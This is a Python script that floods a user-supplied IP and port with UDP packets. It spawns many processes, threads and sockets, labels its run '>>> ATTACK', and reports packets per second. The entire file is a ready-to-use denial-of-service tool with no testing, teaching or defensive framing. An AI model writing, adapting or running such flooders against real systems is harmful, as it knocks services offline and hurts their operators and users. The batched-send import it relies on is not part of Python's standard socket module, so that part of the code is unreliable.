#!/usr/bin/env python3
import socket
import threading
import multiprocessing
import time
import random
import os

try:
    from socket import sendmmsg, MSG_DONTWAIT
    HAS_SENDMMSG = True
except:
    HAS_SENDMMSG = False

def create_socket():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1024 * 1024 * 1024)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
    except:
        pass
    sock.setblocking(False)
    return sock

def udp_worker(target_ip, target_port, packet_size, duration, sockets_per_thread, batch_size, thread_count, stop_event, result_queue):
    payload = random.randbytes(packet_size)
    target = (target_ip, target_port)
    stop_time = time.time() + duration
    
    if HAS_SENDMMSG and batch_size > 1:
        msgs = [(payload, target) for _ in range(batch_size)]
    
    def worker():
        socks = [create_socket() for _ in range(sockets_per_thread)]
        count = 0
        idx = 0
        
        while not stop_event.is_set() and time.time() < stop_time:
            sock = socks[idx % sockets_per_thread]
            idx += 1
            
            if HAS_SENDMMSG and batch_size > 1:
                try:
                    count += sendmmsg(sock, msgs, MSG_DONTWAIT)
                except:
                    pass
            else:
                try:
                    sock.sendto(payload, target)
                    count += 1
                except:
                    pass
        
        for s in socks:
            s.close()
        return count
    
    threads = []
    results = [0] * thread_count
    
    def wrap(i):
        results[i] = worker()
    
    for i in range(thread_count):
        t = threading.Thread(target=wrap, args=(i,))
        t.daemon = True
        t.start()
        threads.append(t)
    
    for t in threads:
        t.join()
    
    result_queue.put(sum(results))

def main():
    target_ip = input("IP: ").strip()
    target_port = int(input("Port: "))
    duration = int(input("Time: "))
    
    cores = multiprocessing.cpu_count()
    processes = cores * 2
    threads_per_process = 100
    sockets_per_thread = 4
    psize = 1400
    
    if HAS_SENDMMSG:
        batch = 256
    else:
        batch = 0
    
    stop_event = multiprocessing.Event()
    result_queue = multiprocessing.Queue()
    procs = []
    
    total_threads = processes * threads_per_process
    total_sockets = total_threads * sockets_per_thread
    
    print(f"\n>>> ATTACK {target_ip}:{target_port}")
    print(f">>> {processes} processes x {threads_per_process} threads = {total_threads} threads")
    print(f">>> {total_sockets} sockets | batch={batch}")
    
    for _ in range(processes):
        p = multiprocessing.Process(target=udp_worker, args=(target_ip, target_port, psize, duration, sockets_per_thread, batch, threads_per_process, stop_event, result_queue))
        p.start()
        procs.append(p)
    
    time.sleep(duration)
    stop_event.set()
    
    for p in procs:
        p.terminate()
    
    total = 0
    while not result_queue.empty():
        total += result_queue.get()
    
    print(f"\n>>> {total:,} packets | {total/duration:,.0f} pps | {total/duration/1000000:,.2f} Mpps")

if __name__ == "__main__":
    multiprocessing.freeze_support()
    main()
